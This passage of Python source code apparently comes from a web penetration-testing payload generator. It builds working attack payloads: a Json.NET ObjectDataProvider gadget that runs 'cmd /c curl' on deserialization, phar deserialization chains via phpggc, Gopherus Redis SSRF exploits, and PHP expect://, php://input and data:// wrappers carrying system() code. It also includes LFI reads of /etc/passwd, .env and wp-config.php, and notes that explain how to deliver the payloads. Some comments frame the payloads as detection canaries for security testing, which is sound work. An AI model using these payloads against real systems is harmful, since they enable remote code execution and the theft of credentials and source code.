    # 2026-12-01): no callout on .NET Framework 4.8.1 (BF or Json.NET), and its SMB leg can send the
    # target account's NTLM credentials to the host in the path — not acceptable for detection.
    # ysonet refuses an unsupported formatter (rc 127) -> _run_ysonet returns None -> skipped.
    # Both need the token in a DNS name, so they're skipped for a path-form OOB address
    # ('host:9000/<token>'), same rule as the nslookup canary (_oob_dns_host).
    DOTNET_LOOKUP_GADGETS = (
        ("ObjRef", "tcp://{host}:8080/oob"),
        ("WbemClassObjectUnmarshal", "{host}"),
    )

    def _dotnet_lookup_oob_payloads(self, formatter: str, oob_domain: str) -> Mutations:
        host = self._oob_dns_host(oob_domain)
        if not host:
            return []
        results: Mutations = []
        for gadget, template in self.DOTNET_LOOKUP_GADGETS:
            target = template.format(host=host)
            b64 = self._run_ysonet(formatter, gadget, target)
            if b64:
                payload = self._make_payload("dotnet_lookup_oob", f"{formatter}/{gadget}: dns lookup", target, b64)
                payload["note"] = (
                    f"Blind OOB lookup canary via ysonet {gadget} — on deserialization the target resolves "
                    f"{host} (no process is created); a DNS hit on this vector's token confirms the sink "
                    "deserialized the payload. It proves deserialization, not code execution."
                )
                results.append(payload)
        return results

    def _dotnet_jsonnet_oob_payload(self, url: str, command: str = "") -> Mutations:
        """Hand-built Json.NET $type ObjectDataProvider OOB canary. Only meaningful for a Json.NET
        ($type) sink — sending this JSON text to a BinaryFormatter/ViewState sink is a format mismatch
        that just produces a parse-error 500 (bug G, 2026-11-21: /api/import-bin got '7B-22-24-74…')."""
        command = command or f"curl {url}"
        kind = "dns" if command.startswith("nslookup") else "http"
        raw = (
            '{"$type":"System.Windows.Data.ObjectDataProvider, PresentationFramework, '
            'Version=4.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35",'
            '"MethodName":"Start",'
            '"MethodParameters":{"$type":"System.Collections.ObjectModel.ObservableCollection`1'
            '[[System.String, mscorlib]], System.ObjectModel",'
            f'"$values":["cmd","/c {command}"]}},'
            '"ObjectInstance":{"$type":"System.Diagnostics.Process, System"}}'
        )
        b64 = base64.b64encode(raw.encode()).decode()
        # `command` (not `url`) — 2026-12-02: passing url made the nslookup variant report
        # command="http://<token>…/" (extension showed "fetch http://…") while it actually runs
        # `nslookup <token>…`. Same field the ysonet branch fills (_mutate_dotnet_oob).
        payload = self._make_payload("dotnet_jsonnet_oob", f"ObjectDataProvider: {kind} callback", command, b64)
        payload["payload_raw"] = raw
        payload["note"] = (
            f"Blind OOB canary — if TypeNameHandling.All deserializes this, the target fetches {url}; "
            "check the collector log for this vector's token. Needs classic .NET Framework (WPF GAC)."
        )
        return [payload]


    GOPHERUS_PATH = get_tool_path("gopherus")


    WRAPPER_TEST_COMMANDS = TEST_COMMANDS

    def _mutate_wrapper(self) -> Mutations:
        if self.probe == "rce":
            return self._mutate_wrapper_expect()
        if self.probe == "phar_deser":
            return self._mutate_wrapper_phar()
        if self.probe == "ssrf":
            return self._mutate_wrapper_ssrf()
        if self.probe == "php_input":
            return self._mutate_wrapper_php_input()
        if self.probe == "code_inject":
            return self._mutate_wrapper_data()
        if self.probe == "lfi":
            return self._mutate_wrapper_lfi()
        if self.probe == "traversal":
            return self._mutate_wrapper_traversal()
        if self.probe == "stream":
            return self._mutate_wrapper_stream()
        return []

    def _mutate_wrapper_expect(self) -> Mutations:
        results: Mutations = []
        for cmd in self.WRAPPER_TEST_COMMANDS:
            raw = f"expect://{cmd}"
            b64 = base64.b64encode(raw.encode()).decode()
            payload = self._make_payload("wrapper_expect", "expect://", cmd, b64)
            payload["payload_raw"] = raw
            payload["note"] = "Requires the 'expect' PHP extension to be enabled on the target"
            results.append(payload)
        return results

    def _mutate_wrapper_phar(self) -> Mutations:
        results: Mutations = []
        chains = self.__resolve_php_chain()

        if not os.path.exists(self.PHPGGC_PATH):
            return [{
                "error": "phpggc not found",
                "hint": f"Place phpggc at: {self.PHPGGC_PATH}",
                "command": f"php phpggc {chains[0]} system id -p phar -o payload.phar",
            }]

        for chain in list(chains)[:3]:
            for ptype in self._phpggc_functions(chain, self.PHP_TYPE):
                for cmd in self.TEST_COMMANDS:
                    try:
                        proc = subprocess.run(
                            ["php", self.PHPGGC_PATH] + self._phpggc_args(chain, ptype, cmd) + ["-p", "phar", "-o", "-"],
                            capture_output=True, timeout=15,
                        )
                    except (subprocess.SubprocessError, OSError, UnicodeDecodeError):
                        continue

                    if proc.returncode != 0 or not proc.stdout:
                        continue

                    b64 = base64.b64encode(proc.stdout).decode()
                    payload = self._make_payload("wrapper_phar", chain, cmd, b64)
                    payload["function"] = ptype
                    payload["note"] = (
                        "Upload this .phar to the target (e.g. via avatar/file upload), then trigger "
                        "deserialization by referencing phar://<uploaded_path>/test.txt in a "
                        "file-operation sink (file_exists, is_file, fopen, etc.)"
                    )
                    results.append(payload)

        if not results:
            return [{
                "error": "phpggc found but could not execute any chain",
                "hint": "Check that 'php' is installed and on PATH (run 'php -version' to verify)",
                "command": f"php {self.PHPGGC_PATH} {chains[0]} system id -p phar -o payload.phar",
            }]

        return results

    _PYTHON2_CANDIDATES = ["python2", "py -2", r"C:\Python27\python.exe"]

    def _find_python2(self) -> list[str] | None:
        for candidate in self._PYTHON2_CANDIDATES:
            cmd = candidate.split()
            try:
                result = subprocess.run(cmd + ["--version"], capture_output=True, timeout=5)
                if result.returncode == 0:
                    return cmd
            except (FileNotFoundError, OSError):
                continue
        return None

    def _mutate_wrapper_ssrf(self) -> Mutations:
        oob_domain = get_oob_domain()
        if oob_domain:
            raw = (
                f"gopher://{oob_domain}:80/_GET /oob-ssrf-check HTTP/1.1%0D%0A"
                f"Host: {oob_domain}%0D%0A%0D%0A"
            )
            b64 = base64.b64encode(raw.encode()).decode()
            canary_payload = self._make_payload("wrapper_ssrf_oob_canary", "gopher/oob-canary", None, b64)
            canary_payload["payload_raw"] = raw
            canary_payload["note"] = f"Blind SSRF confirmation — check {oob_domain}'s interaction log for an inbound connection"
            canary_result: Mutations = [canary_payload]
        else:
            canary_result = []

        python2 = self._find_python2()
        if os.path.exists(self.GOPHERUS_PATH) and python2:
            try:
                proc = subprocess.run(
                    python2 + [self.GOPHERUS_PATH, "--exploit", "redis"],
                    capture_output=True, text=True, timeout=15,
                )
                if proc.returncode == 0 and proc.stdout.strip():
                    raw = proc.stdout.strip()
                    b64 = base64.b64encode(raw.encode()).decode()
                    payload = self._make_payload("wrapper_ssrf_gopher", "gopherus/redis", None, b64)
                    payload["payload_raw"] = raw
                    payload["note"] = "Generated via Gopherus — review before use, may contain destructive Redis commands"
                    return canary_result + [payload]
            except (subprocess.SubprocessError, OSError, UnicodeDecodeError):
                pass

        redis_hosts = list(dict.fromkeys(["127.0.0.1", self._extract_host()]))
        probe_results: Mutations = []
        for h in redis_hosts:
            raw = f"gopher://{h}:6379/_INFO%0D%0A"
            b64 = base64.b64encode(raw.encode()).decode()
            payload = self._make_payload("wrapper_ssrf_gopher", f"manual/redis-info-probe/{h}", None, b64)
            payload["payload_raw"] = raw
            payload["note"] = (
                "Benign Redis INFO probe (non-destructive) to confirm SSRF reaches an internal Redis instance. "
                "Redis is almost always bound to 127.0.0.1 from the vulnerable server's own point of view, not "
                "the target's public hostname — try 127.0.0.1 first, the target's own host only as a secondary "
                "guess. Gopherus not found — install for richer Redis/Memcached RCE payloads."
            )
            probe_results.append(payload)
        return canary_result + probe_results

    def _mutate_wrapper_php_input(self) -> Mutations:
        results: Mutations = []
        for cmd in self.WRAPPER_TEST_COMMANDS:
            raw = f"<?php system('{cmd}'); ?>"
            b64 = base64.b64encode(raw.encode()).decode()
            payload = self._make_payload("wrapper_php_input", "php://input", cmd, b64)
            payload["payload_raw"] = raw
            payload["note"] = (
                "Send this as the raw POST body while the vulnerable parameter/include points to php://input"
            )
            results.append(payload)
        return results

    def _mutate_wrapper_data(self) -> Mutations:
        results: Mutations = []
        for cmd in self.WRAPPER_TEST_COMMANDS:
            code = f"<?php system('{cmd}'); ?>"
            data_uri = f"data://text/plain;base64,{base64.b64encode(code.encode()).decode()}"
            b64 = base64.b64encode(data_uri.encode()).decode()
            payload = self._make_payload("wrapper_data", "data://", cmd, b64)
            payload["payload_raw"] = data_uri
            payload["note"] = "Requires the sink to include()/require() the wrapper output as PHP code"
            results.append(payload)
        return results

    SOURCE_DISCLOSURE_FILES = ["index.php", "config.php", "wp-config.php", ".env"]

    def _mutate_wrapper_lfi(self) -> Mutations:
        targets = [
            ("file:///etc/passwd", "Unix credential file"),
            ("file://C:\\Windows\\win.ini", "Windows config file"),
        ]
        for filename in self.SOURCE_DISCLOSURE_FILES:
            targets.append((
                f"php://filter/convert.base64-encode/resource={filename}",
                f"Source code disclosure ({filename})",
            ))
        results: Mutations = []
        for raw, desc in targets:
            b64 = base64.b64encode(raw.encode()).decode()
            payload = self._make_payload("wrapper_lfi", desc, None, b64)
            payload["payload_raw"] = raw
            results.append(payload)
        return results

    def _mutate_wrapper_traversal(self) -> Mutations:
        raw = "glob:///etc/*"
        b64 = base64.b64encode(raw.encode()).decode()
        payload = self._make_payload("wrapper_traversal", "glob://", None, b64)
        payload["payload_raw"] = raw
        payload["note"] = (
            "glob:// only implements directory-listing stream methods — works with opendir()/"
            "readdir()/scandir()/DirectoryIterator sinks, NOT with include()/file_get_contents()/"
            "fopen(). Also only lists matching names, does not read file contents. "
            "Adjust path per target OS."
        )
        return [payload]

    def _mutate_wrapper_stream(self) -> Mutations:
        raw = "php://filter/convert.base64-encode|zlib.deflate/resource=index.php"
        b64 = base64.b64encode(raw.encode()).decode()
        payload = self._make_payload("wrapper_stream", "php://filter (chained)", None, b64)
        payload["payload_raw"] = raw
        payload["note"] = (
            "Multiple filters stacked with '|' inside a single php://filter wrapper (applied "
            "left to right) — the correct way to chain filters. Nesting compress.zlib:// around "
            "a separate php://filter/... URL does NOT work: zlib expects real compressed bytes "
            "following it, not the base64 text that convert.base64-encode produces."
        )
        return [payload]

    def _extract_host(self) -> str:
        url = self.vector.get("url") or ""
        hostname = urlparse(url).hostname
        return hostname or "TARGET_HOST"
